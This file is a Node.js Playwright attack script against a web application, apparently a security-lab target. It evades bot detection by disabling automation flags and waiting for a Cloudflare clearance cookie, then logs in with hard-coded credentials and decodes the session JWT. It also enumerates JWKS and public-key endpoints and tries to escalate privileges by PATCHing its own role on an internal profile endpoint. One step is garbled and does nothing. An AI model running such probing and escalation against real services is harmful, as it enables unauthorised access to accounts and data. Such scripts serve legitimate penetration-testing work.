const { chromium } = require('playwright-core');
const fs = require('fs');
const BASE='https://21ef652b-0b43-4745-8a89-757408533160.redx.site';
(async () => {
  const browser = await chromium.launch({headless:true, args:['--disable-blink-features=AutomationControlled']});
  const context = await browser.newContext({
    userAgent: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    viewport: {width: 1366, height: 768}
  });
  const page = await context.newPage();
  const out=[];
  const log=(k,v)=>{ out.push(k+'='+(typeof v==='string'?v:JSON.stringify(v))); };
  try {
    await page.goto(BASE+'/', {waitUntil:'domcontentloaded', timeout:60000});
    // wait for cf_clearance cookie
    let cf=false;
    for (let i=0;i<12;i++) {
      await page.waitForTimeout(5000);
      const cookies = await context.cookies();
      if (cookies.some(c=>c.name==='cf_clearance')) { cf=true; break; }
    }
    log('CF_CLEARANCE', cf);
    // 1. login as alice
    const login = await page.evaluate(async () => {
      const r = await fetch('/api/auth/login', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({email:'alice@vaultsync.io', password:'Password123!'})});
      return {status:r.status, body: await r.text()};
    });
    log('LOGIN', login);
    let token=null;
    try { const j=JSON.parse(login.body); token=j.access_token||j.token; } catch(e){}
    log('TOKEN', token);
    if (token) {
      const payload = JSON.parse(Buffer.from(token.split('.')[1].replace(/-/g,'+').replace(/_/g,'/'),'base64').toString());
      const header = JSON.parse(Buffer.from(token.split('.')[0].replace(/-/g,'+').replace(/_/g,'/'),'base64').toString());
      log('JWT_HEADER', header);
      log('JWT_PAYLOAD', payload);
      const authH = {'Content-Type':'application/json','Authorization':'Bearer '+token};
      // 2. probe JWKS endpoints
      for (const p of ['/.well-known/jwks.json','/api/.well-known/jwks.json','/api/auth/jwks','/api/auth/jwks.json','/api/jwks','/api/jwks.json','/api/auth/keys','/api/keys','/api/auth/public-key','/api/auth/publickey']) {
        const r = await page.evaluate(async (u) => { const res = await fetch(u); return {status:res.status, body:(await res.text()).slice(0,800)}; }, p);
        log('PROBE '+p, r);
      }
      // 3. try internal profile patch with own token
      const uid = payload.sub || payload.user_id;
      const patch = await page.evaluate(async (u,h) => {
        const res = await fetch(u, {method:'PATCH', headers:h, body: JSON.stringify({role:'auditor'})});
        return {status:res.status, body:(await res.text()).slice(0,800)};
      }, '/api/internal/users/'+uid+'/profile', authH);
      log('PATCH_INTERNAL', patch);
      // 4. check current user info
      const me = await page.evaluate(async (h) => { const res = await fetch('/api/users/'+encodeURIComponent(arguments), {}); }, authH).catch(e=>'ERR');
      const docs = await page.evaluate(async (h) => { const res = await fetch('/api/documents', {headers:h}); return {status:res.status, body:(await res.text()).slice(0,800)}; }, authH);
      log('DOCS', docs);
    }
  } catch(e) { out.push('ERROR '+e.stack); }
  fs.writeFileSync('ce-result.txt', out.join('\n\n'));
  await browser.close();
})();
